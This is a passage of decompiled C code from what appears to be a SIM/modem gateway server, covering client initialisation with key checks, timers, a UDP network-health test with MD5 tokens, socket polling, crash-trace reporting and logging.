            param_1[0x14] = (int)pcVar2;
          }
          if (*(int *)(iVar3 + 0x30) != 0) {
            pcVar2 = strdup(*(char **)(iVar3 + 0x30));
            param_1[0x26] = (int)pcVar2;
          }
          param_1[0x1b] = *(int *)(iVar3 + 0x20);
          param_1[0x1c] = *(int *)(iVar3 + 0x24);
          *(undefined1 *)(param_1 + 0x1d) = *(undefined1 *)(iVar3 + 0x18);
          *(undefined1 *)((int)param_1 + 0x75) = *(undefined1 *)(iVar3 + 0x19);
          *(undefined1 *)((int)param_1 + 0x76) = *(undefined1 *)(iVar3 + 0x1a);
          *(undefined1 *)((int)param_1 + 0x77) = *(undefined1 *)(iVar3 + 0x1b);
          iVar4 = sim_min_binding_in_group(iVar1,(short)param_1[8]);
          param_1[0x23] = iVar4 + 1;
          auto_reset_sim_binding_count(iVar1,(short)param_1[8]);
        }
        *(undefined1 *)((int)param_1 + 0x27) = 0x14;
        param_1[0x1a] = 0x1e;
        iVar4 = _create_timer(35000,param_1,cli_expiry,"cli_expiry");
        param_1[1] = iVar4;
        start_timer(param_1[1],0xffffffff);
        iVar4 = _create_timer(10000,param_1,mission_expiry,"mission_expiry");
        param_1[3] = iVar4;
        iVar4 = _create_timer(10000,param_1,mission_expiry2,"mission_expiry2");
        param_1[4] = iVar4;
        iVar4 = _create_timer(10000,param_1,mission_expiry3,"mission_expiry3");
        param_1[5] = iVar4;
        iVar4 = _create_timer(300000,param_1,sleeping_expiry,"sleeping_expiry");
        param_1[6] = iVar4;
        send_dev_state(*(undefined4 *)(iVar1 + 0x2c),param_1[7],*(undefined1 *)((int)param_1 + 0x26)
                       ,0xb);
        if (param_3 == '\x02') {
          send_dev_state(*(undefined4 *)(iVar1 + 0x2c),param_1[7],
                         *(undefined1 *)((int)param_1 + 0x26),0x14);
          send_dev_state(*(undefined4 *)(iVar1 + 0x2c),param_1[7],
                         *(undefined1 *)((int)param_1 + 0x26),0x1e);
          if (local_scheduler != 0) {
            set_module_state(param_1[7],"Logout");
          }
        }
        if (*(char *)((int)param_1 + 0x26) == '\x01') {
          local_2c = "SIM";
        }
        else {
          local_2c = "Module";
        }
        dlog(0,"tcp_client_init","svr.c",0x498,"cli gid=%d id=%d type=%s key=%s imei_type=%d",
             (short)param_1[8],param_1[7],local_2c,param_1[0x13],(char)param_1[0x24]);
        if (param_3 == '\x01') {
          iVar4 = _create_timer(1000,param_1,cli_schedule_update,"cli_schedule_update");
          param_1[0x20] = iVar4;
          param_1[0x1e] = *(int *)(iVar3 + 0x34);
          sim_sch_set(param_1,0);
          if (param_1[0x21] == 0) {
            if (param_1[0x1b] == -1) {
              local_1c = -1;
            }
            else {
              local_1c = param_1[0x1b] / 0x3c;
            }
            send_dev_called_time
                      (*(undefined4 *)(iVar1 + 0x2c),param_1[7],local_1c,0xffffffff,0xffffffff,0,0,0
                      );
          }
          else {
            if (*(int *)(param_1[0x21] + 0x1c) == -1) {
              local_24 = -1;
            }
            else {
              local_24 = *(int *)(param_1[0x21] + 0x1c) / 0x3c;
            }
            if (param_1[0x1b] == -1) {
              local_20 = -1;
            }
            else {
              local_20 = param_1[0x1b] / 0x3c;
            }
            send_dev_called_time
                      (*(undefined4 *)(iVar1 + 0x2c),param_1[7],local_20,local_24,
                       *(undefined4 *)(param_1[0x21] + 0x20),0,0,0);
          }
        }
        local_38 = 0;
      }
    }
    else {
      dlog(0,"tcp_client_init","svr.c",0x464,"key not match!");
      cli_expiry(param_1);
      local_38 = 0xffffffff;
    }
  }
  return local_38;
}



/* FUNCTION cli_update @ 0805a8fb */

void cli_update(int param_1,int param_2,char param_3)

{
  int iVar1;
  undefined4 local_1c;
  int local_10;
  
  if (param_3 == '\x01') {
    local_1c = *(undefined4 *)(param_1 + 0x1c);
  }
  else {
    local_1c = *(undefined4 *)(param_1 + 0x20);
  }
  local_10 = datalist_first(local_1c);
  while( true ) {
    if (local_10 == 0) {
      return;
    }
    iVar1 = datalist_itdata(local_10);
    if (*(int *)(iVar1 + 0x1c) == param_2) break;
    local_10 = datalist_next(local_10);
  }
  cli_expiry(iVar1);
  return;
}



/* FUNCTION svr_tcp_accept_callback @ 0805a973 */

void svr_tcp_accept_callback(undefined4 param_1,undefined4 param_2,int param_3)

{
  socklen_t local_20;
  sockaddr local_1c;
  int local_c;
  int local_8;
  
  local_20 = 0x10;
  local_c = accept(param_3,&local_1c,&local_20);
  if (local_c < 0) {
    dlog(0,"svr_tcp_accept_callback","svr.c",0x4c1,"accept failed: %m\n");
  }
  else {
    local_8 = client_create_null(param_1,1,local_c);
    if (local_8 == 0) {
      logsyserr(0,"svr_tcp_accept_callback","svr.c",0x4c5);
    }
    else {
      register_sock(local_c,1,local_8,cli_tcp_callback);
    }
  }
  return;
}



/* FUNCTION svr_create @ 0805aa3d */

int * svr_create(void)

{
  uint16_t uVar1;
  char *__nptr;
  int iVar2;
  int *piVar3;
  int *local_1c;
  uint local_14;
  
  local_14 = 0xdacb;
  __nptr = (char *)app_getopt("lcport",0);
  if (__nptr != (char *)0x0) {
    local_14 = strtoul(__nptr,(char **)0x0,0);
  }
  local_1c = malloc(0x40);
  if (local_1c == (int *)0x0) {
    logsyserr(0,"svr_create","svr.c",0x4d7);
    local_1c = (int *)0x0;
  }
  else {
    piVar3 = local_1c;
    for (iVar2 = 0x10; iVar2 != 0; iVar2 = iVar2 + -1) {
      *piVar3 = 0;
      piVar3 = piVar3 + 1;
    }
    iVar2 = socket_init(local_14 & 0xffff);
    *local_1c = iVar2;
    if (*local_1c < 0) {
      free(local_1c);
      dlog(0,"svr_create","svr.c",0x4de,"listen sock failed!: %m");
      local_1c = (int *)0x0;
    }
    else {
      local_1c[1] = local_14;
      register_sock(*local_1c,1,local_1c,svr_callback);
      local_1c[3] = 0;
      local_1c[4] = 0;
      local_1c[5] = 0;
      local_1c[6] = 0;
      *(undefined2 *)(local_1c + 3) = 2;
      uVar1 = htons(0xdacc);
      *(uint16_t *)((int)local_1c + 0xe) = uVar1;
      iVar2 = tcp_bind(0xffffffff,local_1c + 3,0x10);
      local_1c[2] = iVar2;
      if (local_1c[2] < 0) {
        close(*local_1c);
        free(local_1c);
        dlog(0,"svr_create","svr.c",0x4eb,"listen tcp sock failed!: %m");
        local_1c = (int *)0x0;
      }
      else {
        iVar2 = listen(local_1c[2],5);
        if (iVar2 < 0) {
          dlog(0,"svr_create","svr.c",0x4f0,"cannot listen: %m\n");
          close(*local_1c);
          close(local_1c[2]);
          free(local_1c);
          local_1c = (int *)0x0;
        }
        else {
          register_sock(local_1c[2],1,local_1c,svr_tcp_accept_callback);
          iVar2 = create_datalist();
          local_1c[8] = iVar2;
          if (local_1c[8] == 0) {
            free(local_1c);
            logsyserr(0,"svr_create","svr.c",0x4fb);
            local_1c = (int *)0x0;
          }
          else {
            datalist_init(local_1c[8]);
            iVar2 = create_datalist();
            local_1c[7] = iVar2;
            if (local_1c[7] == 0) {
              free(local_1c);
              logsyserr(0,"svr_create","svr.c",0x502);
              local_1c = (int *)0x0;
            }
            else {
              datalist_init(local_1c[7]);
              iVar2 = create_datalist();
              local_1c[10] = iVar2;
              if (local_1c[10] == 0) {
                free(local_1c);
                logsyserr(0,"svr_create","svr.c",0x509);
                local_1c = (int *)0x0;
              }
              else {
                datalist_init(local_1c[10]);
                iVar2 = create_datalist();
                local_1c[9] = iVar2;
                if (local_1c[9] == 0) {
                  free(local_1c);
                  logsyserr(0,"svr_create","svr.c",0x510);
                  local_1c = (int *)0x0;
                }
                else {
                  datalist_init(local_1c[9]);
                  local_1c[0xe] = 0x32;
                  iVar2 = _create_timer(600000,local_1c,scheduler_polling,"scheduler_polling");
                  local_1c[0xc] = iVar2;
                  iVar2 = _create_timer(600000,local_1c,scheduler_force,"scheduler_force");
                  local_1c[0xd] = iVar2;
                  iVar2 = manager_create(local_1c);
                  local_1c[0xb] = iVar2;
                  iVar2 = app_getopt("syslog",0);
                  if (iVar2 != 0) {
                    local_1c[0xf] = 1;
                  }
                  dlog(0,"svr_create","svr.c",0x51e,"server created! local port=%d",local_14);
                }
              }
            }
          }
        }
      }
    }
  }
  return local_1c;
}



/* FUNCTION reopen_sock @ 0805af2b */

undefined4 reopen_sock(int *param_1)

{
  int iVar1;
  undefined4 local_8;
  
  dlog(0,"reopen_sock","svr.c",0x525,"reopen sock!");
  unregister_sock(*param_1,param_1,svr_callback);
  close(*param_1);
  iVar1 = socket_init(param_1[1] & 0xffff);
  *param_1 = iVar1;
  if (*param_1 < 0) {
    free(param_1);
    dlog(0,"reopen_sock","svr.c",0x52a,"listen sock failed!: %m");
    local_8 = 0xffffffff;
  }
  else {
    param_1[0xe] = 0x32;
    register_sock(*param_1,1,param_1,svr_callback);
    local_8 = 0;
  }
  return local_8;
}



/* FUNCTION get_cli_by_id @ 0805b021 */

int get_cli_by_id(int param_1,char param_2,int param_3)

{
  int iVar1;
  undefined4 local_20;
  int local_10;
  
  if (param_2 == '\x01') {
    local_20 = *(undefined4 *)(param_1 + 0x1c);
  }
  else {
    local_20 = *(undefined4 *)(param_1 + 0x20);
  }
  local_10 = datalist_first(local_20);
  while( true ) {
    if (local_10 == 0) {
      return 0;
    }
    iVar1 = datalist_itdata(local_10);
    if (*(int *)(iVar1 + 0x1c) == param_3) break;
    local_10 = datalist_next(local_10);
  }
  return iVar1;
}



/* FUNCTION handle_network_checking_ack @ 0805b0a0 */

void handle_network_checking_ack
               (int param_1,int param_2,undefined4 param_3,char param_4,uint param_5,int param_6)

{
  int iVar1;
  int iVar2;
  int iVar3;
  undefined4 local_30;
  timeval local_20;
  int local_18;
  int *local_10;
  
  local_18 = 0;
  if ((param_2 == 0) && (param_1 != 0)) {
    if (param_4 == '\x01') {
      local_30 = *(undefined4 *)(param_1 + 0x1c);
    }
    else {
      local_30 = *(undefined4 *)(param_1 + 0x20);
    }
    local_18 = search_exist_id(local_30,param_3);
  }
  else if (param_2 != 0) {
    local_18 = param_2;
  }
  if (local_18 != 0) {
    iVar2 = md5cmp(*(undefined4 *)(local_18 + 0x4c),param_6);
    if (iVar2 == 0) {
      local_10 = (int *)(param_6 + 0x20);
      gettimeofday(&local_20,(__timezone_ptr_t)0x0);
      iVar2 = *local_10;
      iVar1 = local_10[1];
      iVar3 = local_18 + 0xa0;
      *(int *)(local_18 + 0xa4) = *(int *)(local_18 + 0xa4) + 1;
      if (param_5 < 0x1e) {
        *(int *)(param_5 * 0xc + iVar3 + 0x14) = *(int *)(param_5 * 0xc + iVar3 + 0x14) + 1;
        *(__time_t *)(param_5 * 0xc + iVar3 + 0x1c) =
             (local_20.tv_sec - iVar2) * 1000000 + (local_20.tv_usec - iVar1);
        if (1 < *(int *)(param_5 * 0xc + iVar3 + 0x14)) {
          *(int *)(local_18 + 0xb0) = *(int *)(local_18 + 0xb0) + 1;
        }
      }
      else {
        *(int *)(local_18 + 0xac) = *(int *)(local_18 + 0xac) + 1;
      }
    }
  }
  return;
}



/* FUNCTION network_health_report @ 0805b210 */

undefined4 network_health_report(int param_1,int param_2)

{
  char *local_28;
  undefined4 local_24;
  uint local_1c;
  int local_18;
  int local_14;
  
  if (*(int *)(param_2 + 0xa8) < 0x1e) {
    local_24 = 0;
  }
  else {
    local_1c = 0;
    local_14 = 0;
    for (local_18 = 0; local_18 < 0x1e; local_18 = local_18 + 1) {
      if (*(int *)(local_18 * 0xc + param_2 + 0xb4) == 0) {
        local_1c = local_1c + 1;
      }
      else {
        local_14 = local_14 + *(int *)(local_18 * 0xc + param_2 + 0xbc);
      }
    }
    if ((int)local_1c < 0x1e) {
      local_14 = local_14 / (int)(0x1e - local_1c);
    }
    send_dev_nettest_result
              (*(undefined4 *)(param_1 + 0x2c),*(undefined4 *)(param_2 + 0x1c),
               *(undefined1 *)(param_2 + 0x26),*(uint *)(param_2 + 0xa8) & 0xff,
               *(uint *)(param_2 + 0xa4) & 0xff,local_1c & 0xff,*(uint *)(param_2 + 0xac) & 0xff,
               *(uint *)(param_2 + 0xb0) & 0xff,local_14);
    if (*(char *)(param_2 + 0x26) == '\x02') {
      local_28 = "Module";
    }
    else {
      local_28 = "SIM";
    }
    dlog(0,"network_health_report","udptest.c",0x51,
         "cli%d %s send=%d recv=%d lost=%d bad=%d dup=%d delay=%d",*(undefined4 *)(param_2 + 0x1c),
         local_28,*(undefined4 *)(param_2 + 0xa8),*(undefined4 *)(param_2 + 0xa4),local_1c,
         *(undefined4 *)(param_2 + 0xac),*(undefined4 *)(param_2 + 0xb0),local_14);
    *(undefined4 *)(param_2 + 0xa8) = 0;
    local_24 = 1;
  }
  return local_24;
}



/* FUNCTION network_checking @ 0805b409 */

void network_checking(undefined4 *param_1)

{
  size_t sVar1;
  int iVar2;
  ssize_t sVar3;
  undefined4 local_10c;
  undefined4 local_108;
  undefined4 local_104;
  undefined4 local_100;
  uchar local_ec [64];
  __suseconds_t local_ac;
  __time_t local_a8;
  undefined2 local_a4;
  undefined2 local_a2;
  __time_t local_a0;
  __suseconds_t local_9c;
  undefined2 local_98;
  undefined2 local_96;
  undefined4 local_94;
  undefined4 local_90;
  undefined4 local_8c;
  undefined4 local_88;
  undefined4 local_84;
  timeval local_20;
  int *local_18;
  size_t local_14;
  size_t local_10;
  
  memset(&local_a0,0,0x80);
  local_a8 = 0x43215678;
  local_a2 = 100;
  local_a4 = 2;
  local_ac = param_1[7];
  local_14 = snprintf((char *)local_ec,0x40,"%s%d%x",(char *)param_1[0x13],param_1[0x2a],param_1[7])
  ;
  MD5(local_ec,local_14,(uchar *)&local_10c);
  local_a0 = local_a8;
  local_9c = local_ac;
  local_98 = local_a2;
  local_96 = local_a4;
  local_94 = param_1[0x2a];
  local_90 = local_10c;
  local_8c = local_108;
  local_88 = local_104;
  local_84 = local_100;
  local_10 = 0x20;
  gettimeofday(&local_20,(__timezone_ptr_t)0x0);
  sVar1 = local_10;
  *(__time_t *)((int)&local_a0 + local_10) = local_20.tv_sec;
  *(__suseconds_t *)((int)&local_9c + sVar1) = local_20.tv_usec;
  local_10 = local_10 + 8;
  stop_timer(param_1[0x28]);
  local_18 = (int *)*param_1;
  iVar2 = network_health_report(local_18,param_1);
  if (iVar2 == 0) {
    sVar3 = sendto(*local_18,&local_a0,local_10,0x40,(sockaddr *)(param_1 + 0xe),param_1[0x12]);
    if (sVar3 < 0) {
      logsyserr(0,"network_checking","udptest.c",0x69);
    }
    param_1[0x2a] = param_1[0x2a] + 1;
    start_timer(param_1[0x28],0xffffffff);
  }
  return;
}



/* FUNCTION start_network_checking @ 0805b650 */

void start_network_checking(int param_1)

{
  udptest_init(param_1 + 0xa0,param_1);
  network_checking(param_1);
  return;
}



/* FUNCTION udptest_init @ 0805b67a */

void udptest_init(int *param_1,undefined4 param_2)

{
  int iVar1;
  
  if (*param_1 == 0) {
    iVar1 = _create_timer(200,param_2,network_checking,"network_checking");
    *param_1 = iVar1;
  }
  iVar1 = *param_1;
  memset(param_1,0,0x17c);
  *param_1 = iVar1;
  return;
}



/* FUNCTION md5cmp @ 0805b6e4 */

undefined4 md5cmp(char *param_1,int param_2)

{
  int iVar1;
  byte *pbVar2;
  undefined1 uVar3;
  undefined1 uVar4;
  undefined4 local_80;
  byte local_7c [32];
  uchar local_5c [64];
  uint local_1c;
  int local_18;
  byte *local_14;
  size_t local_10;
  
  local_1c = *(uint *)(param_2 + 4);
  local_18 = *(int *)(param_2 + 0xcU);
  uVar3 = (int *)0xfffffffb < (int *)(param_2 + 0xcU);
  local_14 = (byte *)(param_2 + 0x10);
  uVar4 = local_14 == (byte *)0x0;
  local_10 = snprintf((char *)local_5c,0x40,"%s%d%x",param_1,local_18,local_1c);
  MD5(local_5c,local_10,local_7c);
  iVar1 = 0x10;
  pbVar2 = local_7c;
  do {
    if (iVar1 == 0) break;
    iVar1 = iVar1 + -1;
    uVar3 = *pbVar2 < *local_14;
    uVar4 = *pbVar2 == *local_14;
    pbVar2 = pbVar2 + 1;
    local_14 = local_14 + 1;
  } while ((bool)uVar4);
  if ((!(bool)uVar3 && !(bool)uVar4) == (bool)uVar3) {
    local_80 = 0;
  }
  else {
    local_80 = 0xffffffff;
  }
  return local_80;
}



/* FUNCTION syslog @ 0805b7b8 */

void syslog(int __pri,char *__fmt,...)

{
  char local_34 [32];
  time_t local_14;
  char **local_10;
  FILE *local_c;
  tm *local_8;
  
  local_14 = time((time_t *)0x0);
  local_8 = localtime(&local_14);
  sprintf(local_34,"cdr%04d%02d%02d",local_8->tm_year,local_8->tm_mon + 1,local_8->tm_mday);
  local_c = fopen(local_34,"a+t");
  local_10 = &__fmt;
  vfprintf(local_c,(char *)__pri,local_10);
  fclose(local_c);
  index_3117 = index_3117 + 1;
  return;
}



/* FUNCTION write_log @ 0805b85e */

void write_log(int param_1,int param_2)

{
  char *__fmt;
  time_t local_94;
  char local_90 [128];
  tm *local_10;
  
  memset(local_90,0,0x80);
  local_94 = time((time_t *)0x0);
  local_10 = localtime(&local_94);
  __fmt = "SIM%d call_time=%d %02d-%02d %02d:%02d:%02d\n";
  sprintf(local_90,"SIM%d call_time=%d %02d-%02d %02d:%02d:%02d\n",param_1,param_2,
          local_10->tm_mon + 1,local_10->tm_mday,local_10->tm_hour,local_10->tm_min,local_10->tm_sec
         );
  syslog((int)local_90,__fmt);
  return;
}



/* FUNCTION svr_write_syslog @ 0805b91b */

void svr_write_syslog(char *param_1,undefined1 param_2)

{
  char cVar1;
  uint uVar2;
  char *__fmt;
  char *pcVar3;
  undefined4 local_21c;
  char local_218 [512];
  undefined1 *local_18;
  tm *local_14;
  
  memset(local_218,0,0x200);
  local_21c = time((time_t *)0x0);
  local_14 = localtime(&local_21c);
  local_18 = &param_2;
  vsnprintf(local_218,0x1ff,param_1,local_18);
  uVar2 = 0xffffffff;
  pcVar3 = local_218;
  do {
    if (uVar2 == 0) break;
    uVar2 = uVar2 - 1;
    cVar1 = *pcVar3;
    pcVar3 = pcVar3 + 1;
  } while (cVar1 != '\0');
  __fmt = (char *)(0x1ff - (~uVar2 - 1));
  uVar2 = 0xffffffff;
  pcVar3 = local_218;
  do {
    if (uVar2 == 0) break;
    uVar2 = uVar2 - 1;
    cVar1 = *pcVar3;
    pcVar3 = pcVar3 + 1;
  } while (cVar1 != '\0');
  snprintf(local_218 + (~uVar2 - 1),(size_t)__fmt,",%02d-%02d %02d:%02d:%02d\n",local_14->tm_mon + 1
           ,local_14->tm_mday,local_14->tm_hour,local_14->tm_min,local_14->tm_sec);
  syslog((int)local_218,__fmt);
  return;
}



/* FUNCTION search_exist_id @ 0805ba81 */

int search_exist_id(undefined4 param_1,int param_2)

{
  int iVar1;
  int local_c;
  
  local_c = datalist_first(param_1);
  while( true ) {
    if (local_c == 0) {
      return 0;
    }
    iVar1 = datalist_itdata(local_c);
    if (*(int *)(iVar1 + 0x1c) == param_2) break;
    local_c = datalist_next(local_c);
  }
  return iVar1;
}



/* FUNCTION find_registered_sock @ 0805bad8 */

int find_registered_sock(int param_1,int param_2,int param_3)

{
  int local_8;
  
  local_8 = 0;
  while( true ) {
    if (pfd_count <= local_8) {
      return -1;
    }
    if (((*(int *)(local_8 * 8 + pfd_list) == param_1) &&
        (*(int *)(local_8 * 8 + pfd_call_backs) == param_2)) &&
       (*(int *)(local_8 * 8 + 4 + pfd_call_backs) == param_3)) break;
    local_8 = local_8 + 1;
  }
  return local_8;
}



/* FUNCTION unregister_object @ 0805bb51 */

void unregister_object(int param_1)

{
  int local_8;
  
  for (local_8 = 0; local_8 < pfd_count; local_8 = local_8 + 1) {
    if (*(int *)(local_8 * 8 + pfd_call_backs) == param_1) {
      *(undefined4 *)(local_8 * 8 + pfd_list) = 0xffffffff;
      *(undefined2 *)(local_8 * 8 + 4 + pfd_list) = 0;
      pfd_defrag = pfd_defrag + 1;
    }
  }
  scheduler_delete_all(&__app_thread_scheduler,param_1);
  return;
}



/* FUNCTION unregister_sock @ 0805bbce */

void unregister_sock(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  int iVar1;
  
  iVar1 = find_registered_sock(param_1,param_2,param_3);
  if (-1 < iVar1) {
    *(undefined4 *)(iVar1 * 8 + pfd_list) = 0xffffffff;
    *(undefined2 *)(iVar1 * 8 + 4 + pfd_list) = 0;
    pfd_defrag = pfd_defrag + 1;
  }
  return;
}



/* FUNCTION register_sock @ 0805bc22 */

int register_sock(undefined4 param_1,undefined2 param_2,undefined4 param_3,undefined4 param_4)

{
  int iVar1;
  void *pvVar2;
  
  iVar1 = find_registered_sock(param_1,param_3,param_4);
  if (-1 < iVar1) {
    *(undefined2 *)(iVar1 * 8 + 4 + (int)pfd_list) = param_2;
    return iVar1;
  }
  if (pfd_size < pfd_count + 1) {
    iVar1 = pfd_size + 0x10;
    pvVar2 = realloc(pfd_list,iVar1 * 8);
    if (pvVar2 == (void *)0x0) {
      return -1;
    }
    pfd_list = pvVar2;
    pvVar2 = realloc(pfd_call_backs,iVar1 * 8);
    if (pvVar2 == (void *)0x0) {
      return -1;
    }
    pfd_size = iVar1;
    pfd_call_backs = pvVar2;
  }
  *(undefined4 *)(pfd_count * 8 + (int)pfd_list) = param_1;
  *(undefined2 *)(pfd_count * 8 + 4 + (int)pfd_list) = param_2;
  *(undefined4 *)(pfd_count * 8 + (int)pfd_call_backs) = param_3;
  *(undefined4 *)(pfd_count * 8 + 4 + (int)pfd_call_backs) = param_4;
  pfd_count = pfd_count + 1;
  return pfd_count;
}



/* FUNCTION pfd_defragment @ 0805bd66 */

void pfd_defragment(void)

{
  undefined4 *puVar1;
  undefined4 uVar2;
  int iVar3;
  int local_10;
  int local_c;
  
  local_10 = 0;
  local_c = 0;
  do {
    if (pfd_count <= local_c) {
LAB_0805bdb6:
      for (; iVar3 = pfd_list, local_c < pfd_count; local_c = local_c + 1) {
        if (*(int *)(local_c * 8 + pfd_list) != -1) {
          puVar1 = (undefined4 *)(local_c * 8 + pfd_list);
          uVar2 = puVar1[1];
          *(undefined4 *)(local_10 * 8 + pfd_list) = *puVar1;
          *(undefined4 *)(local_10 * 8 + 4 + iVar3) = uVar2;
          iVar3 = pfd_call_backs;
          puVar1 = (undefined4 *)(local_c * 8 + pfd_call_backs);
          uVar2 = puVar1[1];
          *(undefined4 *)(local_10 * 8 + pfd_call_backs) = *puVar1;
          *(undefined4 *)(local_10 * 8 + 4 + iVar3) = uVar2;
          local_10 = local_10 + 1;
        }
      }
      pfd_defrag = 0;
      pfd_count = local_10;
      return;
    }
    if (*(int *)(local_c * 8 + pfd_list) == -1) {
      local_10 = local_c;
      local_c = local_c + 1;
      goto LAB_0805bdb6;
    }
    local_c = local_c + 1;
  } while( true );
}



/* FUNCTION sigio_handler @ 0805be5d */

void sigio_handler(void)

{
  signal(0xd,sigio_handler);
  dlog(0,"sigio_handler","app.c",0xc9,"SIGPIPE!");
  return;
}



/* FUNCTION send_debug_message @ 0805be98 */

void send_debug_message(void *param_1,size_t param_2)

{
  if (debug_server_addr != (sockaddr *)0x0) {
    dlog(0,"send_debug_message","app.c",0xd7,"sending info to debug server...");
    sendto(debug_sock,param_1,param_2,0,debug_server_addr,debug_server_addrlen);
  }
  return;
}



/* FUNCTION dump_call_stack @ 0805beef */

void dump_call_stack(undefined4 param_1,undefined4 param_2,undefined4 param_3)

{
  int iVar1;
  char *param3;
  int iVar2;
  void *param4;
  size_t local_14;
  int local_10;
  
  ptr_2._0_4_ = param_3;
  iVar1 = __btrace_from(param_1,param_2,0x80672c4,0xff);
  if (-1 < iVar1) {
    local_14 = 0;
    for (local_10 = 0; local_10 < iVar1; local_10 = local_10 + 1) {
      param4 = *(void **)(ptr_2 + local_10 * 4);
      param3 = (char *)addr_to_name(*(undefined4 *)(ptr_2 + local_10 * 4));
      iVar2 = sprintf(buf_3 + local_14,"%d: %s:[%p]\n",local_10,param3,param4);
      local_14 = local_14 + iVar2;
    }
    send_debug_message(buf_3,local_14);
    write(0,buf_3,local_14);
    fsync(0);
    close(0);
  }
  return;
}



/* FUNCTION init_random_seed @ 0805bfcc */

void init_random_seed(void)

{
  ssize_t sVar1;
  uint uVar2;
  uint local_20;
  timeval local_1c;
  char *local_10;
  uint local_c;
  int local_8;
  
  local_c = 0;
  gettimeofday(&local_1c,(__timezone_ptr_t)0x0);
  local_c = local_c ^ local_1c.tv_usec ^ local_1c.tv_sec;
  local_8 = open("/dev/audio",0x800);
  if (-1 < local_8) {
    sVar1 = read(local_8,&local_20,4);
    if (0 < sVar1) {
      local_c = local_c ^ local_20;
    }
    close(local_8);
  }
  local_10 = getenv("USERNAME");
  if ((local_10 != (char *)0x0) || (local_10 = getenv("USER"), local_10 != (char *)0x0)) {
    uVar2 = r5_hash(local_10,0xffffffff);
    local_c = local_c ^ uVar2;
  }
  srand(local_c);
  return;
}



/* FUNCTION app_atexit @ 0805c09e */

void app_atexit(void)

{
  int local_8;
  
  dlog(0,"app_atexit","app.c",0x17d,"exiting ...");
  flush_log_msg();
  for (local_8 = 0; local_8 < 0x100; local_8 = local_8 + 1) {
    fsync(local_8);
    close(local_8);
  }
  return;
}



/* FUNCTION app_init @ 0805c0ff */

undefined4 app_init(undefined4 param_1,undefined4 param_2,int param_3,undefined4 param_4)

{
  int iVar1;
  
  if (param_3 != 0) {
    iVar1 = parse_args(param_1,param_2,param_3);
    if (iVar1 < 0) {
                    /* WARNING: Subroutine does not return */
      exit(-1);
    }
    load_config_file(param_3,param_4);
    load_env(param_3);
  }
  scheduler_init(&__app_thread_scheduler);
  signal(0xd,sigio_handler);
  atexit(app_atexit);
  return 0;
}



/* FUNCTION dispatch_sock_events @ 0805c185 */

void dispatch_sock_events(int param_1)

{
  int iVar1;
  uint local_10;
  int local_c;
  
  local_c = 0;
  while ((local_c < pfd_count && (param_1 != 0))) {
    if ((*(short *)(local_c * 8 + 6 + pfd_list) != 0) && (-1 < *(int *)(local_c * 8 + pfd_list))) {
      local_10 = 0;
      if (((*(ushort *)(local_c * 8 + 6 + pfd_list) & 1) != 0) ||
         ((*(ushort *)(local_c * 8 + 6 + pfd_list) & 2) != 0)) {
        local_10 = 1;
      }
      if ((*(ushort *)(local_c * 8 + 6 + pfd_list) & 4) != 0) {
        local_10 = local_10 | 4;
      }
      if ((*(ushort *)(local_c * 8 + 6 + pfd_list) & 0xfff8) != 0) {
        local_10 = local_10 | 8;
        dlog(0,"dispatch_sock_events","app.c",0x1d4,"error: %d",
             *(undefined4 *)(local_c * 8 + pfd_list));
      }
      iVar1 = log_function_enter(*(undefined4 *)(local_c * 8 + 4 + pfd_call_backs));
      if (iVar1 != 0) {
        (**(code **)(local_c * 8 + 4 + pfd_call_backs))
                  (*(undefined4 *)(local_c * 8 + pfd_call_backs),local_10,
                   *(undefined4 *)(local_c * 8 + pfd_list));
      }
      log_function_exit(*(undefined4 *)(local_c * 8 + 4 + pfd_call_backs));
      *(undefined2 *)(local_c * 8 + 6 + pfd_list) = 0;
      param_1 = param_1 + -1;
    }
    local_c = local_c + 1;
  }
  return;
}



/* FUNCTION app_run @ 0805c346 */

uint app_run(void)

{
  int iVar1;
  int local_c;
  
  while (quit_flag == 0) {
    if (pfd_defrag != 0) {
      pfd_defragment();
    }
    iVar1 = poll(pfd_list,pfd_count,0);
    if (0 < iVar1) {
      dispatch_sock_events(iVar1);
    }
    if (iVar1 < 0) {
      logsyserr(0,"app_run","app.c",0x1ea);
    }
    iVar1 = timer_check_timeout();
    if (pfd_defrag != 0) {
      pfd_defragment();
    }
    iVar1 = poll(pfd_list,pfd_count,iVar1);
    if (0 < iVar1) {
      dispatch_sock_events(iVar1);
    }
    if (iVar1 < 0) {
      logsyserr(0,"app_run","app.c",500);
    }
  }
  for (local_c = 0; local_c < 1000; local_c = local_c + 1) {
    timer_check_timeout();
  }
  return quit_flag & 0xffff;
}



/* FUNCTION _app_schedule @ 0805c44a */

void _app_schedule(void)

{
  int iVar1;
  
  if (pfd_defrag != 0) {
    pfd_defragment();
  }
  iVar1 = poll(pfd_list,pfd_count,0);
  if (0 < iVar1) {
    dispatch_sock_events(iVar1);
  }
  timer_check_timeout();
  return;
}



/* FUNCTION app_quit @ 0805c495 */

void app_quit(ushort param_1)

{
  quit_flag = param_1 | 0xff0000;
  return;
}



/* FUNCTION find_option @ 0805c4a8 */

int * find_option(int *param_1,char *param_2,size_t param_3)

{
  size_t sVar1;
  int iVar2;
  int *local_8;
  
  do {
    if (*param_1 == 0) {
      if (param_2 == (char *)0x0) {
        local_8 = param_1;
      }
      else {
        local_8 = (int *)0x0;
      }
      return local_8;
    }
    if ((int)param_3 < 1) {
      if ((param_2 != (char *)0x0) && (iVar2 = strcmp((char *)*param_1,param_2), iVar2 == 0)) {
        return param_1;
      }
    }
    else {
      sVar1 = strlen((char *)*param_1);
      if ((sVar1 == param_3) && (iVar2 = strncmp((char *)*param_1,param_2,param_3), iVar2 == 0)) {
        return param_1;
      }
    }
    param_1 = param_1 + 5;
  } while( true );
}



/* FUNCTION find_option_short @ 0805c538 */

int * find_option_short(int *param_1,char param_2)

{
  while( true ) {
    if (*param_1 == 0) {
      return (int *)0x0;
    }
    if ((char)param_1[1] == param_2) break;
    param_1 = param_1 + 5;
  }
  return param_1;
}



/* FUNCTION find_optent @ 0805c571 */

int * find_optent(char *param_1)

{
  int iVar1;
  int *local_8;
  
  local_8 = app_optlist;
  while( true ) {
    if (local_8 == (int *)0x0) {
      return (int *)0x0;
    }
    if (((char *)*local_8 == param_1) ||
       (((param_1 != (char *)0x0 && (*local_8 != 0)) &&
        (iVar1 = strcmp((char *)*local_8,param_1), iVar1 == 0)))) break;
    local_8 = (int *)local_8[5];
  }
  return local_8;
}



/* FUNCTION parse_list @ 0805c5d3 */

int parse_list(int param_1,int *param_2,char param_3)

{
  int local_c;
  
  for (local_c = 0;
